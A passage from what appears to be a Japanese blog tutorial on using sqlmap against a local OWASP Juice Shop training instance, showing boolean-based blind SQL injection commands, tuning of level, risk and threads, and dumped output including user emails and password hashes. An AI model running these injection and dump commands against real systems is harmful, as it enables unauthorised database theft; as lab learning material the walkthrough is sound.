[INFO] GET parameter 'q' appears to be 'AND boolean-based blind - WHERE or HAVING clause' injectable (with --string="The")
```

これは、UNIONインジェクションだと、戻り値の文字列が長い場合トリミングされている可能性があるが、Booleanベースで試せる場合は、結果はTrueかFalseだけなので、トリミングされようがないので期待ができる。

一旦、Ctrl-Cでsqlmapを抜けて、無駄にLevelやRiskを上げて実行したくないので、数値を最低限に抑え、さらに上記でヒントをもらった、Booleanベースのテストのみに絞る。ちなみに、levelは2にしないと反応しなかったので、以下がミニマム。

ここで重要な概念が、techiniqueオプションのフラグはデフォルトで、「BEUSTQ」の全てがセットされている。この中でも、TやSはサーバーをダウンさせる可能性があるというか、Tはダウンする。なので、LevelやRiskを上げる場合は、出来る限り必要なフラグだけにするということ。

```
$ sqlmap -u "http://mercury.localdomain:8001/rest/products/search?q=a" -p "q" --dbms=sqlite --dump-all --technique=B --level=2
```

非常にスローなペースで出力結果が出続けるが、これは裏で1文字1文字に対して、データベースがTrue/Falseを返すかのテストをしている。とてもじゃないが手動では出来ない技だ。WireSharkで、HTTPリクエストを見ると、凄まじいクエリが投げられているのが分かり面白い。

そして、途中途中でレインボー攻撃可能なハッシュが見つかると、「do you want to store hashes to a temporary file for eventual further processing with other tools」と、「do you want to crack them via a dictionary-based attack?」と聞いてくるが、先述したようにどちらも「N」を選択。

とにかく長い時間がかかるが、ようやく終了した。

```
[13:48:25] [CRITICAL] unable to connect to the target URL. sqlmap is going to retry the request(s)

[13:48:25] [WARNING] unable to enumerate the columns for table 'sqlite_sequence'
[13:48:25] [INFO] retrieved: 
[13:48:25] [WARNING] unable to enumerate the columns for table 'PrivacyRequests'
[13:48:25] [INFO] retrieved: 
[13:48:26] [WARNING] unable to enumerate the columns for table 'Feedbacks'
[13:48:26] [INFO] retrieved: 
[13:48:26] [WARNING] unable to enumerate the columns for table 'Recycles'
[13:48:26] [INFO] retrieved: 
[13:48:26] [WARNING] unable to enumerate the columns for table 'Complaints'
[13:48:26] [INFO] retrieved: 
[13:48:26] [WARNING] unable to enumerate the columns for table 'Challenges'
[13:48:26] [INFO] retrieved: 
[13:48:26] [WARNING] unable to enumerate the columns for table 'Memories'
[13:48:26] [INFO] retrieved:          
[13:48:30] [WARNING] unable to enumerate the columns for table 'Captchas'
[13:48:30] [INFO] retrieved: 
[13:48:30] [WARNING] unable to enumerate the columns for table 'SecurityAnswers'
[13:48:30] [INFO] retrieved: 
[13:48:30] [WARNING] unable to enumerate the columns for table 'ImageCaptchas'
[13:48:30] [INFO] retrieved: 
[13:48:30] [WARNING] unable to enumerate the columns for table 'Quantities'
[13:48:30] [INFO] retrieved: 
[13:48:30] [WARNING] unable to enumerate the columns for table 'Products'
[13:48:30] [INFO] retrieved: 
[13:48:30] [WARNING] unable to enumerate the columns for table 'Addresses'
[13:48:30] [INFO] retrieved: 
[13:48:31] [WARNING] unable to enumerate the columns for table 'Deliveries'
[13:48:31] [INFO] retrieved: 
[13:48:31] [WARNING] unable to enumerate the columns for table 'BasketItems'
[13:48:31] [WARNING] HTTP error codes detected during run:
500 (Internal Server Error) - 51 times
[13:48:31] [INFO] fetched data logged to text files under '~/.local/share/sqlmap/output/mercury.localdomain'
```

まだいくつか失敗している。

今度は、失敗しているテーブルを１つ指定して、LevelとRiskを少し上げ、勿論、--techniqueフラグでサーバーをダウンさせないように、Bだけ指定。

さらに、もうここまで来ると早く終わらせたいので、--threadsに3を指定して実行。

```
$ sqlmap -u "http://mercury.localdomain:8001/rest/products/search?q=a" --level=3 risk=2 --technique=B -T Memories --dump --threads=3
```

成功。threadオプション、超早い！

```
Database: <current>
Table: Memories
[5 entries]
+----+--------+------------------------------------------------------+--------------------------------+-----------------------------------------------------------------------------------------------------+--------------------------------+
| id | UserId | caption                                              | createdAt                      | imagePath                                                                                           | updatedAt                      |
+----+--------+------------------------------------------------------+--------------------------------+-----------------------------------------------------------------------------------------------------+--------------------------------+
| 1  | 13     | ? #zatschi #whoneedsfourlegs                        | 2023-03-12 03:10:07.676 +00:00 | assets/public/images/uploads/?-#zatschi-#whoneedsfourlegs-1572600969477.jpg                        | 2023-03-12 03:10:07.676 +00:00 |
| 2  | 4      | Magn(et)ificent!                                     | 2023-03-12 03:10:07.678 +00:00 | assets/public/images/uploads/magn(et)ificent!-1571814229653.jpg                                     | 2023-03-12 03:10:07.678 +00:00 |
| 3  | 4      | My rare collectors item! [$( ° ʖ °)$] | 2023-03-12 03:10:07.679 +00:00 | assets/public/images/uploads/my-rare-collectors-item!-[$(-°-ʖ-°)$]-1572603645543.jpg | 2023-03-12 03:10:07.679 +00:00 |
| 4  | 18     | I love going hiking here...                          | 2023-03-12 03:10:19.360 +00:00 | assets/public/images/uploads/favorite-hiking-place.png                                              | 2023-03-12 03:10:19.360 +00:00 |
| 5  | 19     | My old workplace...                                  | 2023-03-12 03:10:19.405 +00:00 | assets/public/images/uploads/IMG_4253.jpg                                                           | 2023-03-12 03:10:19.405 +00:00 |
+----+--------+------------------------------------------------------+--------------------------------+-----------------------------------------------------------------------------------------------------+--------------------------------+

[13:58:43] [INFO] table 'SQLite_masterdb.Memories' dumped to CSV file '~/.local/share/sqlmap/output/mercury.localdomain/dump/SQLite_masterdb/Memories.csv'                                                                                                                                                       
[13:58:43] [INFO] fetched data logged to text files under '~/.local/share/sqlmap/output/mercury.localdomain'
```

他のテーブルも同じ要領で全て取得できる。

さらにここで注目したいのは、最後に出ているこれらの結果の保存場所について。このディレクトリを見てみる。

```
$ ls ~/.local/share/sqlmap/output/mercury.localdomain/dump/SQLite_masterdb 

Baskets.csv  Cards.csv  Memories.csv  Memories.csv.1  Memories.csv.2  Memories.csv.3  Memories.csv.4  Users.csv  Wallets.csv

$ cat ~/.local/share/sqlmap/output/mercury.localdomain/dump/SQLite_masterdb/Users.csv 

id,role,email,isActive,password,username,createdAt,deletedAt,updatedAt,totpSecret,deluxeToken,lastLoginIp,profileImage
9,admin,J12934@juice-sh.op,1,0192023a7bbd73250516f069df18b500,<blank>,2023-03-12 03:08:04.241 +00:00,NULL,2023-03-12 03:08:04.241 +00:00,<blank>,<blank>,<blank>,assets/public/images/uploads/defaultAdmin.png
15,customer,accountant@juice-sh.op,1,e541ca7ecf72b8d1286474fc613e5e45,<blank>,2023-03-12 03:08:04.245 +00:00,NULL,2023-03-12 03:08:04.245 +00:00,<blank>,<blank>,<blank>,assets/public/images/uploads/default.svg
1,customer,admin@juice-sh.op,1,0c36e517e3fa95aabf1bbffc6744a4ef,<blank>,2023-03-12 03:08:04.247 +00:00,NULL,2023-03-12 03:08:04.247 +00:00,<blank>,<blank>,<blank>,assets/public/images/uploads/default.svg
11,admin,amy@juice-sh.op,1,6edd9d726cbdc873c539e41ae8757b8c,bkimminich,2023-03-12 03:08:04.249 +00:00,NULL,2023-03-12 03:08:04.249 +00:00,<blank>,<blank>,<blank>,assets/public/images/uploads/defaultAdmin.png
（省略）
```

ちゃんとファイルに保存されている。

後から、じっくり見ることも出来るし、途中省略したハッシュの複合もゆっくり出来る。

### まとめ

nmapなんかもそうだけど、公式を見るとオプションなんかかなりの量があって一瞬折れそうになるが、全部覚える必要なんかないので、実際に叩きながら必要に応じて調べていくといい。

また、クセや感覚、考え方やニュアンス的なものも多いので、これらはドキュメントでは上手く伝わらないので触り続けることが一番の近道。道具に慣れるというのは、こういうことかと実感した。
